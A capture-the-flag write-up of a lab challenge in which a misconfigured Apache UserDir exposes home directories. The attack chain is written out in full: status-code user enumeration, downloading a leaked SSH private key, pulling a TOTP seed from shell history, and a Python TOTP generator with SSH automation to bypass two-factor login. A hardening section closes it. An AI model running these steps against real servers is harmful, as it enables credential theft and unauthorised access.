- **Category:** Web misconfiguration, credential disclosure, two-factor bypass
- Entry point

`http://home.nren.tcc/`

- **Root cause:** Apache UserDir was pointed at the home directory itself instead of `~/public_html`, publishing every dotfile. The TOTP seed had been typed on a command line and survived in `.bash_history`.
- **Skills:** mod\_userdir enumeration, status-code oracles, shell-history forensics, TOTP generation, SSH keyboard-interactive automation

<p class="flag"><span>Flag</span><code>FLAG{qPb2-qVV8-WwkZ-Kq7G}</code></p>

## The brief

The NREN-TCC research community runs a shared secure terminal server. It has just gained a feature that is still in testing and has not been announced: every scientist can publish a personal homepage directly from their home directory. The brief calls it convenient, and then adds “perhaps even dangerous”. The task is to work out what that convenience costs.

The second hint is the one that matters: “Nothing exotic here. Standard technologies and conventions are used.” Every link in this chain is a default — Apache mod\_userdir, the `/~user` URL convention, OpenSSH, Google Authenticator. Nothing is exploited in the memory-corruption sense. Each step only reads something the server willingly hands to an anonymous visitor.

## Step 0 — Getting onto the .tcc network

`.tcc` resolves only over the event VPN, so connectivity comes first. Two obstacles are worth recording, because both cost time on a Windows host.

First, the participant profile (`ctfd_ovpn.ovpn`) is OpenVPN, and the server pushes a route for `10.100.0.0/16`. On this machine an unrelated WireGuard tunnel was already active on `10.100.0.37`, so importing the profile on the host would have collided with it. Running the tunnel inside a container keeps the routing conflict entirely out of the host. Second, OpenVPN does not rewrite `/etc/resolv.conf` without an up-script, so the pushed resolver has to be applied by hand. Otherwise `.tcc` still will not resolve even though the tunnel is up.

```
$ docker run -d --name tcc --cap-add=NET_ADMIN --device //dev/net/tun \
      alpine:latest sleep infinity
$ docker exec tcc sh -c 'mkdir -p /work && apk add --no-cache openvpn curl nmap \
      bind-tools openssh-client python3'
$ docker cp ctfd_ovpn.ovpn tcc:/work/ctfd_ovpn.ovpn
$ docker exec tcc sh -c 'openvpn --config /work/ctfd_ovpn.ovpn --daemon --log /tmp/vpn.log'
# PUSH_REPLY: route 10.99.0.0/16, route 10.100.0.0/16, dhcp-option DNS 10.99.0.1
$ docker exec tcc sh -c "grep -oE 'dhcp-option DNS [0-9.]+' /tmp/vpn.log \
      | awk '{print \$3}' | sed 's/^/nameserver /' > /etc/resolv.conf"
$ getent hosts home.nren.tcc
10.99.26.60
```

On Windows and Git Bash, MSYS rewrites arguments that look like Unix paths, so `--device /dev/net/tun` is mangled into a Windows path and `docker run` fails. Write the device as `//dev/net/tun`, or prefix the command with `MSYS_NO_PATHCONV=1`. The same applies to docker cp destinations such as `tcc:/work/file`.

## Step 1 — What the server actually exposes

The host offers exactly two services, and the homepage is pure decoration — a single image, no links, no user list, nothing to crawl.

```
$ nmap -Pn -p- --open home.nren.tcc
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
$ curl -sI http://home.nren.tcc/ | grep Server
Server: Apache/2.4.68 (Debian)
```

Debian plus Apache plus “publish a homepage from your home directory” names the feature without ambiguity: mod\_userdir, reached through the `/~user` convention. There is nothing else on the box to look at, so that is the whole attack surface.

## Step 2 — The UserDir points at the home directory itself

A correct Debian UserDir configuration is `UserDir public_html`, which maps `/~john/` to `/home/john/public_html`, a subdirectory the user fills deliberately. Here the mapping reaches the home directory itself, and directory indexing is left on. The first valid user proves it:

```
$ curl -s http://home.nren.tcc/~john/
<h1>Index of /~john</h1>
<li><a href=".bash_history"> .bash_history</a></li>
<li><a href=".bash_logout">  .bash_logout</a></li>
<li><a href=".bashrc">       .bashrc</a></li>
<li><a href=".local/">       .local/</a></li>
<li><a href=".profile">       .profile</a></li>
```

This is the entire finding in miniature. The published surface is not a web folder the scientist curated, it is everything in their home directory, dotfiles included, served to anonymous visitors with a browsable index. John himself holds nothing sensitive, only a history that mentions an internal GitLab. The question becomes who else has an account.

## Step 3 — A status-code oracle enumerates the users

The server answers `/~name/` in three distinguishable ways, and that split is a reliable existence oracle:

200 with an index — the account exists and its home is world-readable. 403 Forbidden — the server will not serve this name. Non-existent accounts answer this way, and so would a real account whose home is not world-readable. 404 for `/~root/` only — the fingerprint of Debian's stock UserDir disabled root. The module declines to translate the request, so it falls through to the DocumentRoot and simply is not found.

Because 403 is the catch-all answer, the sweep enumerates the accounts with readable homes rather than every account on the box. For a challenge about published homepages, that is exactly the set that matters. Since the one known user is a plain first name, a first-name list is the right wordlist.

```
$ curl -s -o names.txt https://raw.githubusercontent.com/danielmiessler/SecLists/\
master/Usernames/Names/names.txt          # 10,735 entries
$ cat names.txt | xargs -P 30 -I{} sh -c \
    'c=$(curl -s -o /dev/null -w "%{http_code}" "http://home.nren.tcc/~{}/");
     [ "$c" != "403" ] && echo "$c {}"' | sort -u
200 david
200 john
200 karen
200 peter
200 tom
404 root
```

## Step 4 — One home holds key material

Four of the five homes carry nothing but stock dotfiles. Karen's does not:

```
$ curl -s http://home.nren.tcc/~karen/ | grep -oE 'href="[^"]+"'
.bash_history   .bash_logout   .bashrc
.google_authenticator          .local/
.profile        .ssh/          id_ed25519
```

Two names stand out: a Google Authenticator seed file and an SSH private key. Checking what is actually readable is the instructive part, because the file permissions here are mostly right:

```
.ssh/                   403      <- directory is 700, correctly protected
.ssh/authorized_keys    403      <- 600, correctly protected
.google_authenticator   403      <- 600, correctly protected
id_ed25519              200      <- world-readable, and it is the private key
.bash_history           200
```

The 2FA seed file and the whole `.ssh` directory are locked down exactly as they should be. The private key is not, and the reason is visible in Karen's own shell history. She generated it with `-f ~/id_ed25519`, placing it in the home directory instead of inside `~/.ssh`. A key written next to `.ssh`

never inherits that directory's 700 protection, so the one `chmod 700 ~/.ssh` she ran did not cover it. The key downloads cleanly, and it was created with `-N ''` — no passphrase.

## Step 5 — The second factor leaks through shell history

A key alone is not enough; the host is a 2FA gateway. But `.bash_history` is world-readable too, and it records how the second factor was set up:

```
$ curl -s http://home.nren.tcc/~karen/.bash_history
sudo apt-get install -y libpam-google-authenticator qrencode
google-authenticator -t -d -f -r 3 -R 30 -w 3
qrencode -o qr.png 'otpauth://totp/karen@nren-2fa?secret=7PCPRMSL2IMTH3KS&issuer=nren'
ssh-keygen -t ed25519 -N '' -f ~/id_ed25519 -C 'karen@nren-deploy'
cat ~/id_ed25519.pub >> ~/.ssh/authorized_keys
chmod 700 ~/.ssh; chmod 600 ~/.ssh/authorized_keys
ssh -i ~/id_ed25519 karen@localhost
rm -f qr.png
history -w
```

The `qrencode` line is the breach. To render her enrolment QR code, Karen passed the TOTP secret as a command-line argument, so the seed was copied verbatim into her shell history. The protected `.google_authenticator` file never had to be read at all.

The two housekeeping lines at the end are what make this worth dwelling on. `rm -f qr.png` deletes the QR image, and `history -w` flushes the history to disk. The artefact that felt secret was destroyed; the command that created it was deliberately saved. The cleanup was aimed at the wrong object.

## Step 6 — Logging in

`7PCPRMSL2IMTH3KS` is a standard base32 TOTP seed, and the enrolment flags (`-R 30`, six digits, SHA-1) are the defaults, so the code is a plain RFC 6238 computation. OpenSSH reads the verification code from the terminal rather than stdin, so it cannot simply be piped in. `SSH_ASKPASS` with `SSH_ASKPASS_REQUIRE=force` supplies it non-interactively, which is also why the client is launched under `setsid`.

```
$ cat > /tmp/totp.py <<'EOF'
import hmac, hashlib, base64, struct, time
k = base64.b32decode("7PCPRMSL2IMTH3KS")
h = hmac.new(k, struct.pack(">Q", int(time.time()) // 30), hashlib.sha1).digest()
o = h[-1] & 0x0F
print("%06d" % ((struct.unpack(">I", h[o:o+4])[0] & 0x7FFFFFFF) % 1000000))
EOF
$ printf '#!/bin/sh\nexec python3 /tmp/totp.py\n' > /tmp/askpass.sh
$ chmod +x /tmp/askpass.sh
$ SSH_ASKPASS=/tmp/askpass.sh SSH_ASKPASS_REQUIRE=force setsid \
    ssh -i /tmp/karen_key karen@home.nren.tcc
  [ NREN 2FA gateway ] authentication successful
FLAG{qPb2-qVV8-WwkZ-Kq7G}
```

Both factors are satisfied and the gateway prints the flag as its banner. The account runs a forced command rather than granting a shell, so there is nothing further to collect on the host. Authentication itself was the objective.

## Why this works — and the lesson

The striking thing about this box is that the two-factor setup is not broken. The PAM module is configured properly, the seed file is 600, `.ssh` is 700, `authorized_keys` is 600. Judged on its own, Karen's security hygiene passes. Three independent decisions still combined to hand over both factors:

UserDir published $HOME instead of $HOME/public\_html. One path in one config file is the difference between publishing a folder a user fills on purpose and publishing everything they own. Add the inherited Indexes option and the server enumerates the dotfiles for the visitor. The feature was still in testing and unannounced, so the users whose homes it exposed had no idea they were publishing anything.

A passphrase-less private key was written outside ~/.ssh. `ssh-keygen -f ~/id_ed25519` is a small convenience with a large blast radius: the key sits outside the one directory whose permissions were hardened, and `-N ''` means possession is sufficient. Had the key lived in `~/.ssh`, the 700 on that directory would have stopped this chain dead even with UserDir misconfigured.

The TOTP seed was passed as a command-line argument. Secrets on a command line end up in shell history, in ps output, and in process accounting. The file holding the seed was protected; the transcript of creating it was not. Deleting `qr.png` afterwards addressed the visible artefact and missed the durable copy.

The move to take away for an attacker: when a server publishes user-controlled directories, read the dotfiles before anything else. Shell histories, editor backups and stray key files are where credentials actually live, and none of it requires an exploit. The defensive mirror: a second factor only holds if everything that ever touched its seed is as protected as the seed file itself, and a feature that publishes home directories is a change to the threat model of every file in them, not just a new web page.

## Hardening

Set `UserDir public_html` and scope the Directory block to that path. Serve the subdirectory, never $HOME. Disable indexing for user directories (`Options -Indexes`) and deny dotfiles outright, so a future misconfiguration is not immediately fatal. Keep private keys in `~/.ssh` with a passphrase, and audit for key files sitting outside it. Never pass secrets as command-line arguments. Pipe them on stdin or read them from a protected file; for enrolment, render the QR code directly from `google-authenticator` rather than re-typing the seed. Announce features that change what is published, and audit existing home directories before enabling them, not after.

## Appendix — reproduce from a clean machine

```
docker run -d --name tcc --cap-add=NET_ADMIN --device //dev/net/tun alpine sleep infinity
docker exec tcc sh -c 'mkdir -p /work && apk add --no-cache openvpn curl python3 grep'
docker cp ctfd_ovpn.ovpn tcc:/work/ctfd_ovpn.ovpn
docker exec tcc sh -c 'openvpn --config /work/ctfd_ovpn.ovpn --daemon --log /tmp/vpn.log'
sleep 8
docker exec tcc sh -c "grep -oE 'dhcp-option DNS [0-9.]+' /tmp/vpn.log \
    | awk '{print \$3}' | sed 's/^/nameserver /' > /etc/resolv.conf"
docker exec tcc sh -c 'curl -s http://home.nren.tcc/~karen/.bash_history'
docker exec tcc sh -c 'curl -s http://home.nren.tcc/~karen/id_ed25519 -o /tmp/k'
docker exec tcc chmod 600 /tmp/k
docker exec tcc sh -c 'SSH_ASKPASS=/tmp/askpass.sh SSH_ASKPASS_REQUIRE=force setsid \
    ssh -i /tmp/k -o StrictHostKeyChecking=no karen@home.nren.tcc'
```
